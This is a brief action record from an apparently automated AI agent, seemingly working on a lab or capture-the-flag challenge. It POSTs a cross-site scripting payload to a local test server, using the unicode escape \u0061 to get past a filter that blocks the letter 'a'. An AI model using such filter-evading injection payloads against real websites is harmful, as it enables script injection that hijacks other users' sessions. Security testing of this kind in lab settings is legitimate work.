# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"服务端禁用字母 a，改用 \\\\u0061 转义写 alert 执行 alert`XSS`","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"form":{"name":"\";\\u0061lert`XSS`;//"},"method":"POST","save-packet":true,"timeout":10,"url":"http://127.0.0.1:32775/page"},"identifier":"post_xss_unicode_escape"}
```

